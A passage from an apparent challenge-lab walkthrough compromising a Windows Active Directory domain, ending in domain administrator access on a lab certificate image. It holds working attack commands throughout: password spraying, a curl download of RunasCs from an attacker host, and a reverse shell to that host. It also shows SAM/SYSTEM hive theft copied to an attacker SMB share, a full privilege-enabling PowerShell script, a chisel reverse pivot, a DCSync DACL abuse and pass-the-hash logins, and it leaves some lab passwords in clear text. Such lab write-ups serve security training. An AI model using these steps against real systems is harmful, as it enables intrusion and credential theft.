smbclient -L //10.1.164.121 -U 'sern.local/svc_backup%<REDACTED>'
```

```
└─# smbclient -L //10.1.164.121 -U 'sern.local/svc_backup%<REDACTED>'

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	DEV             Disk
	HR              Disk
	IPC$            IPC       Remote IPC
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.1.164.121 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

* We find two new shares which we can access `DEV` , `HR`

> I did enumerate `C$` share before but not able to find anything

* I have downloaded everything from those two shares
* I ran grep to find `passwords`

![grep on downloaded smb files](<../.gitbook/assets/image 1 (12).png>)

* I found a new cred
* I make a `users` file to spray the password

```
nxc smb 10.1.245.129 -u svc_backup -p <REDACTED> --users-export users.txt
```

```
└─# nxc smb 10.1.245.129 -u svc_backup -p <REDACTED> --users-export users.txt
SMB         10.1.245.129    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:sern.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.245.129    445    DC01             [+] sern.local\svc_backup:ibm.2000
SMB         10.1.245.129    445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-                                   
SMB         10.1.245.129    445    DC01             Administrator                 2026-10-06 18:27:48 1       Built-in account for administering the computer/domain
SMB         10.1.245.129    445    DC01             Guest                         <never>             1       Built-in account for guest access to the computer/domain
SMB         10.1.245.129    445    DC01             krbtgt                        2026-10-06 18:19:48 1       Key Distribution Center Service Account
SMB         10.1.245.129    445    DC01             kyoma                         2026-10-07 14:18:14 1
SMB         10.1.245.129    445    DC01             nae                           2026-10-07 14:18:48 0
SMB         10.1.245.129    445    DC01             moeka                         2026-10-07 14:19:29 0
SMB         10.1.245.129    445    DC01             braun                         2026-10-07 14:21:37 0
SMB         10.1.245.129    445    DC01             svc_backup                    2026-10-07 14:30:57 0
SMB         10.1.245.129    445    DC01             [*] Enumerated 8 local users: SERN
SMB         10.1.245.129    445    DC01             [*] Writing 8 local users to users.txt
```

```
└─# nxc smb 10.1.245.129 -u users.txt -p <REDACTED> --continue-on-success
```

```
└─# nxc smb 10.1.245.129 -u users.txt -p <REDACTED> --continue-on-success
SMB         10.1.245.129    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:sern.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.245.129    445    DC01             [-] sern.local\Administrator:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.1.245.129    445    DC01             [-] sern.local\Guest:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.1.245.129    445    DC01             [-] sern.local\krbtgt:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.1.245.129    445    DC01             [-] sern.local\kyoma:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.1.245.129    445    DC01             [+] sern.local\nae:<REDACTED>
SMB         10.1.245.129    445    DC01             [-] sern.local\moeka:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.1.245.129    445    DC01             [-] sern.local\braun:<REDACTED> STATUS_LOGON_FAILURE
SMB         10.1.245.129    445    DC01             [-] sern.local\svc_backup:<REDACTED> STATUS_LOGON_FAILURE

```

* I sprayed the creds on all machine and on all services

```
nxs machines_ip.txt -u nae -p <REDACTED>
```

```
└─# nxs machines_ip.txt -u nae -p <REDACTED>

nxs v0.4.7 machines_ip.txt (3 targets) · probe: 3/3 reachable

  10.1.245.129  5/10  WMI, LDAP, SMB, RDP, WINRM
  10.1.164.121  4/10  WMI, SMB, RDP, WINRM
  10.1.242.195  3/10  SMB, RDP, WINRM

10.1.245.129 · nae:ChipmunKid314 · 5 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [+] LDAP   READ     Enumerated 8 domain users: sern.local
      ↳ Administrator  ·  Guest  ·  krbtgt  ·  kyoma  ·  nae  ·  moeka  ·  braun  ·  svc_backup
  [*] SMB    AUTH     share enumeration unverified
      ↳ name=DC01 · domain=sern.local · signing=True · SMBv1=None · Null Auth=True
  [*] RDP    AUTH     auth ok
  [-] WINRM  NO       WinRM access rejected (authentication or authorization)

10.1.164.121 · nae:ChipmunKid314 · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [*] SMB    AUTH     share enumeration unverified
      ↳ name=FILESRV01 · domain=sern.local · signing=True · SMBv1=None
  [*] RDP    AUTH     auth ok
  [+] WINRM  EXEC     whoami: sern\nae
      ↳ PS> whoami
      ↳ sern\nae

10.1.242.195 · nae:ChipmunKid314 · 3 protocols

  [*] SMB    AUTH     shares parsed; no readable/writable disk shares
      ↳ name=MSGSRV01 · domain=sern.local · signing=True · SMBv1=None
  [*] RDP    AUTH     auth ok
  [-] WINRM  NO       WinRM access rejected (authentication or authorization)
  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:59 · 0:00:00
```

* We see that we have `winrm` access to `FILESRV01`

```
evil-winrm -i 10.1.164.121 -u nae -p <REDACTED>
```

```
─# evil-winrm -i 10.1.164.121 -u nae -p <REDACTED>

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\nae\Documents>
```

## Shell as svc\_backup on FILESRV01

* I download `RunasCs.exe` from my attacker system to a temp directory in `FILESRV01`

```
*Evil-WinRM* PS C:\Users\nae\Documents> cd $env:TEMP
*Evil-WinRM* PS C:\Users\nae\AppData\Local\Temp> curl http://10.200.146.122:1111/RunasCs.exe -o RunasCs.exe
```

* I use that `RunasCs.exe` to get shell as `svc_backup`

```
cmd /c "RunasCs.exe svc_backup <REDACTED> cmd.exe -b -r 10.200.146.122:8888"
```

```
*Evil-WinRM* PS C:\Users\nae\AppData\Local\Temp> cmd /c "RunasCs.exe svc_backup <REDACTED> cmd.exe -b -r 10.200.146.122:8888"

[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-966a2$\Default
[+] Async process 'C:\Windows\system32\cmd.exe' with pid 72 created in background.
```

* I get shell as `svc_backup` in penelope

```
└─# penelope -p 8888
[+] Listening for reverse shells on 0.0.0.0:8888 -> 127.0.0.1 • 192.168.1.115 • 172.17.0.1 • 10.200.146.122
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => FILESRV01 10.1.164.121 Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC 👤 sern\svc_backup 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/akhilbangaru/.penelope/sessions/FILESRV01~10.1.164.121-Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC/2026_12_21-00_24_27-037-sern\svc_backup.log
C:\Windows\system32>whoami
whoami
sern\svc_backup
```

* We see that we have `SeBackupPrivilege` and `SeRestorePrivilege` privilage but those are disabled
* We use the following to script to enable every privilege

{% embed url="https://www.leeholmes.com/adjusting-token-privileges-in-powershell/" %}

{% code title="EnableAllTokenPrivs.ps1 " lineNumbers="true" expandable="true" %}
```powershell
$definition = @'
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using System.Runtime.InteropServices;

namespace Set_TokenPermission
{
    public class SetTokenPriv
    {
        [DllImport("advapi32.dll", ExactSpelling = true, SetLastError = true)]
        internal static extern bool AdjustTokenPrivileges(IntPtr htok, bool disall,
        ref TokPriv1Luid newst, int len, IntPtr prev, IntPtr relen);
        [DllImport("advapi32.dll", ExactSpelling = true, SetLastError = true)]
        internal static extern bool OpenProcessToken(IntPtr h, int acc, ref IntPtr phtok);
        [DllImport("advapi32.dll", SetLastError = true)]
        internal static extern bool LookupPrivilegeValue(string host, string name, ref long pluid);
        [StructLayout(LayoutKind.Sequential, Pack = 1)]
        internal struct TokPriv1Luid
        {
            public int Count;
            public long Luid;
            public int Attr;
        }
        internal const int SE_PRIVILEGE_ENABLED = 0x00000002;
        internal const int SE_PRIVILEGE_DISABLED = 0x00000000;
        internal const int TOKEN_QUERY = 0x00000008;
        internal const int TOKEN_ADJUST_PRIVILEGES = 0x00000020;
        public static void EnablePrivilege()
        {
            bool retVal;
            TokPriv1Luid tp;
            IntPtr hproc = new IntPtr();
            hproc = Process.GetCurrentProcess().Handle;
            IntPtr htok = IntPtr.Zero;

            List<string> privs = new List<string>() {  "SeAssignPrimaryTokenPrivilege", "SeAuditPrivilege", "SeBackupPrivilege",
            "SeChangeNotifyPrivilege", "SeCreateGlobalPrivilege", "SeCreatePagefilePrivilege",
            "SeCreatePermanentPrivilege", "SeCreateSymbolicLinkPrivilege", "SeCreateTokenPrivilege",
            "SeDebugPrivilege", "SeEnableDelegationPrivilege", "SeImpersonatePrivilege", "SeIncreaseBasePriorityPrivilege",
            "SeIncreaseQuotaPrivilege", "SeIncreaseWorkingSetPrivilege", "SeLoadDriverPrivilege",
            "SeLockMemoryPrivilege", "SeMachineAccountPrivilege", "SeManageVolumePrivilege",
            "SeProfileSingleProcessPrivilege", "SeRelabelPrivilege", "SeRemoteShutdownPrivilege",
            "SeRestorePrivilege", "SeSecurityPrivilege", "SeShutdownPrivilege", "SeSyncAgentPrivilege",
            "SeSystemEnvironmentPrivilege", "SeSystemProfilePrivilege", "SeSystemtimePrivilege",
            "SeTakeOwnershipPrivilege", "SeTcbPrivilege", "SeTimeZonePrivilege", "SeTrustedCredManAccessPrivilege",
            "SeUndockPrivilege", "SeUnsolicitedInputPrivilege", "SeDelegateSessionUserImpersonatePrivilege" };

            retVal = OpenProcessToken(hproc, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, ref htok);
            tp.Count = 1;
            tp.Luid = 0;
            tp.Attr = SE_PRIVILEGE_ENABLED;

            foreach (var priv in privs)
            {
                retVal = LookupPrivilegeValue(null, priv, ref tp.Luid);
                retVal = AdjustTokenPrivileges(htok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
            }
        }
    }
}
'@

$type = Add-Type $definition -PassThru
$type[0]::EnablePrivilege() 2>&1
```
{% endcode %}

```
PS C:\Users\svc_backup\Desktop> ./EnableAllTokenPrivs.ps1
./EnableAllTokenPrivs.ps1
PS C:\Users\svc_backup\Desktop> whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

```
PS C:\Users\svc_backup\Desktop> net localgroup "Backup Operators"
net localgroup "Backup Operators"
Alias name     Backup Operators
Comment        Backup Operators can override security restrictions for the sole purpose of backing up or restoring files

Members

-------------------------------------------------------------------------------
SERN\svc_backup
The command completed successfully.
```

* Since we are also part of `Backup Operators` group we could dump `SAM,SYSTEM,SECURITY`
* Now i got so many problems in getting `SAM` and `SYSTEM` from the target machine to mine
* `impacket-reg` would only get me `SAM` but gives me errors for `SYSTEM`
* nxc `backup_operator` module didn’t work too
* At the end i used `smb` to transfer

```
C:\Users\svc_backup\Desktop>reg save HKLM\SAM SAM
reg save HKLM\SAM SAM
The operation completed successfully.

C:\Users\svc_backup\Desktop>reg save HKLM\SYSTEM SYSTEM
reg save HKLM\SYSTEM SYSTEM
The operation completed successfully.
```

```
impacket-smbserver -username svc_backup -password 'ibm.2000' -smb2support -debug share $(pwd)
```

```
C:\Users\svc_backup\Desktop>copy SAM  \\10.200.146.122\share\SAM
copy SAM  \\10.200.146.122\share\SAM
        1 file(s) copied.

C:\Users\svc_backup\Desktop>copy SYSTEM \\10.200.146.122\share\SYSTEM
copy SYSTEM \\10.200.146.122\share\SYSTEM
        1 file(s) copied.
```

* I ran `impacket-secretsdump` to get account hashes of the system

![secretsdump against local sam and system](<../.gitbook/assets/image 2 (11).png>)

## Shell as moeka on MSGRV01

* Using the hash of `moeka` from the `secretsdump` i connected to `MSGRV01` using `winrm`

```
evil-winrm -i 10.1.242.195 -u moeka -H <REDACTED>
```

```
└─# evil-winrm -i 10.1.242.195 -u moeka -H <REDACTED>

Evil-WinRM shell v4.1
evil-winrm -i 10.1.242.195 -u moeka -H <REDACTED>
Info: Establishing connection to remote endpoint
/usr/lib/ruby/gems/3.3.0/gems/rexml-3.4.4/lib/rexml/xpath.rb:67: warning: REXML::XPath.each, REXML::XPath.first, REXML::XPath.match dropped support for nodeset...

Info: Connection successful
```

* I found a `reminders.xls` file while searching for files on system

```
*Evil-WinRM* PS C:\Users\moeka\Documents> cd ..
*Evil-WinRM* PS C:\Users\moeka> tree /f
Folder PATH listing
Volume serial number is 9CE5-D8BE
C:.
+---3D Objects
+---Contacts
+---Desktop
¦       Microsoft Edge.lnk
¦       reminders.xls
¦
+---Documents
+---Downloads
+---Favorites
¦   ¦   Bing.url
¦   ¦
¦   +---Links
+---Links
¦       Desktop.lnk
¦       Downloads.lnk
¦
+---Music
+---Pictures
+---Saved Games
+---Searches
+---Videos
```

* I downloaded the file using `evil-winrrm`

```
*Evil-WinRM* PS C:\Users\moeka\Desktop> download reminders.xls

Info: Downloading C:\Users\moeka\Desktop\reminders.xls to reminders.xls

Info: Download successful!
```

* I open the file to find new creds

![contents of reminders.xls](<../.gitbook/assets/image 3 (9).png>)

* I enumerated `program files` directory to find installed applications

```
*Evil-WinRM* PS C:\Program Files> dir

    Directory: C:\Program Files

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        10/13/2026  11:56 AM                Amazon
d-----         5/21/2026   9:16 AM                Common Files
d-----         9/26/2026   8:31 PM                Internet Explorer
d-----          5/8/2021   1:20 AM                ModifiableWindowsApps
d-----        12/20/2026   8:16 PM                Output Messenger Server
d-----        10/13/2026  11:45 AM                VMware
d-----         9/26/2026   7:06 PM                Windows Defender
d-----         9/26/2026   8:31 PM                Windows Defender Advanced Threat Protection
d-----         9/26/2026   8:31 PM                Windows Mail
d-----         9/26/2026   8:31 PM                Windows Media Player
d-----          5/8/2021   2:35 AM                Windows NT
d-----         9/26/2026   8:31 PM                Windows Photo Viewer
d-----          5/8/2021   1:34 AM                WindowsPowerShell
	
```

* `Output Messenger Server` stands out
* I searched about its ports , I found out it uses multiple ports starting from 14121
* I ran `netstat -ano` to check the application is running

```
netstat -ano
```

```
*Evil-WinRM* PS C:\Program Files> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       920
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       72
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:14118          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:14119          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:14121          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:14122          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:14123          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:14124          0.0.0.0:0              LISTENING       2260
  TCP    0.0.0.0:14131          0.0.0.0:0              LISTENING       3548
  TCP    0.0.0.0:14132          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:14133          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:14135          0.0.0.0:0              LISTENING       4060
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       700
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       536
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1028
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       700
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       244
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       1992
  TCP    0.0.0.0:49672          0.0.0.0:0              LISTENING       676
  TCP    10.1.242.195:139       0.0.0.0:0              LISTENING       4
  TCP    10.1.242.195:5985      10.0.0.247:35496       TIME_WAIT       0
  TCP    10.1.242.195:5985      10.0.0.247:37200       TIME_WAIT       0
  TCP    10.1.242.195:5985      10.0.0.247:37202       ESTABLISHED     4
  TCP    10.1.242.195:53166     10.1.245.129:54383     TIME_WAIT       0
  TCP    10.1.242.195:53169     10.1.245.129:54383     TIME_WAIT       0
  TCP    10.1.242.195:53172     10.1.245.129:54383     ESTABLISHED     700
  TCP    [::]:135               [::]:0                 LISTENING       920
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:3389              [::]:0                 LISTENING       72
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:14118             [::]:0                 LISTENING       4060
  TCP    [::]:14122             [::]:0                 LISTENING       4060
  TCP    [::]:14123             [::]:0                 LISTENING       4
  TCP    [::]:14131             [::]:0                 LISTENING       3548
  TCP    [::]:14132             [::]:0                 LISTENING       4060
  TCP    [::]:14133             [::]:0                 LISTENING       4060
  TCP    [::]:14135             [::]:0                 LISTENING       4060
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49664             [::]:0                 LISTENING       700
  TCP    [::]:49665             [::]:0                 LISTENING       536
  TCP    [::]:49666             [::]:0                 LISTENING       1028
  TCP    [::]:49667             [::]:0                 LISTENING       700
  TCP    [::]:49668             [::]:0                 LISTENING       244
  TCP    [::]:49669             [::]:0                 LISTENING       1992
  TCP    [::]:49672             [::]:0                 LISTENING       676
  TCP    [::1]:49670            [::1]:49671            ESTABLISHED     2260
  TCP    [::1]:49671            [::1]:49670            ESTABLISHED     2260
  UDP    0.0.0.0:123            *:*                                    1044
  UDP    0.0.0.0:3389           *:*                                    72
  UDP    0.0.0.0:5353           *:*                                    1148
  UDP    0.0.0.0:5355           *:*                                    1148
  UDP    0.0.0.0:14124          *:*                                    2260
  UDP    0.0.0.0:14129          *:*                                    4060
  UDP    0.0.0.0:52668          *:*                                    1148
  UDP    0.0.0.0:64126          *:*                                    1148
  UDP    10.1.242.195:137       *:*                                    4
  UDP    10.1.242.195:138       *:*                                    4
  UDP    127.0.0.1:52669        127.0.0.1:52669                        700
  UDP    127.0.0.1:62897        127.0.0.1:62897                        244
  UDP    [::]:123               *:*                                    1044
  UDP    [::]:3389              *:*                                    72
  UDP    [::]:5353              *:*                                    1148
  UDP    [::]:5355              *:*                                    1148
  UDP    [::]:52668             *:*                                    1148
  UDP    [::]:64126             *:*                                    1148
```

* We see that `Output Messenger Server` application ports are on `0.0.0.0` but we don’t find any from `rustscan` scans , maybe firewall is doing something here
* Now since there is firewall blocking `incoming tarffic` i used `--reverse` in chisel to enstablish pivoting

On `MSGSRV01`

```
*Evil-WinRM* PS C:\Users\moeka\Documents> cmd /c "chisel.exe client 10.200.146.122:1234 R:socks"
```

On `Attacker Machine`

```
└─$ chisel server -p 1234 --reverse --socks5
```

* I found a login portal on port `14123` on `MSGSRV01`

![Login portal of output messenger](<../.gitbook/assets/image 4 (7).png>)

![Chat with HelpDesk](<../.gitbook/assets/image 5 (7).png>)

* I logged in using creds `moeka` found in `reminders.xls`
* I found new creds for the user `braun`

![braun has writedacl perms on sern.local](<../.gitbook/assets/image 6 (5).png>)

* We can do `DCsync` using the user `braun`

```
impacket-dacledit -action 'write' -rights 'DCSync' -principal 'braun' -target-dn "DC=sern,DC=local" 'sern.local'/'braun':'<REDACTED>' -dc-ip 10.1.245.129
```

```
└─$ impacket-dacledit -action 'write' -rights 'DCSync' -principal 'braun' -target-dn "DC=sern,DC=local" 'sern.local'/'braun':'<REDACTED>' -dc-ip 10.1.245.129
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

/usr/share/doc/python3-impacket/examples/dacledit.py:390: DeprecationWarning: codecs.open() is deprecated. Use open() instead.
  with codecs.open(self.filename, 'w', 'utf-8') as outfile:
[*] DACL backed up to dacledit-20261221-111019.bak
[*] DACL modified successfully!
```

* I ran `impacket-secretsdump`

```
 impacket-secretsdump sern.local/braun:'<REDACTED>'@10.1.245.129
```

![secretsdump against DC01](<../.gitbook/assets/image 7 (3).png>)

## Shell as administrator on DC01

* Using the `administrator` hash from the `secretsdump` i got shell using `winrm`

```
evil-winrm -i 10.1.245.129 -u Administrator -H <REDACTED>
```

```
└─$ evil-winrm -i 10.1.245.129 -u Administrator -H <REDACTED>

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
```

### root.txt

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
<REDACTED>
```

<figure><img src="../.gitbook/assets/challenge_lab_certificate.jpg" alt=""><figcaption></figcaption></figure>
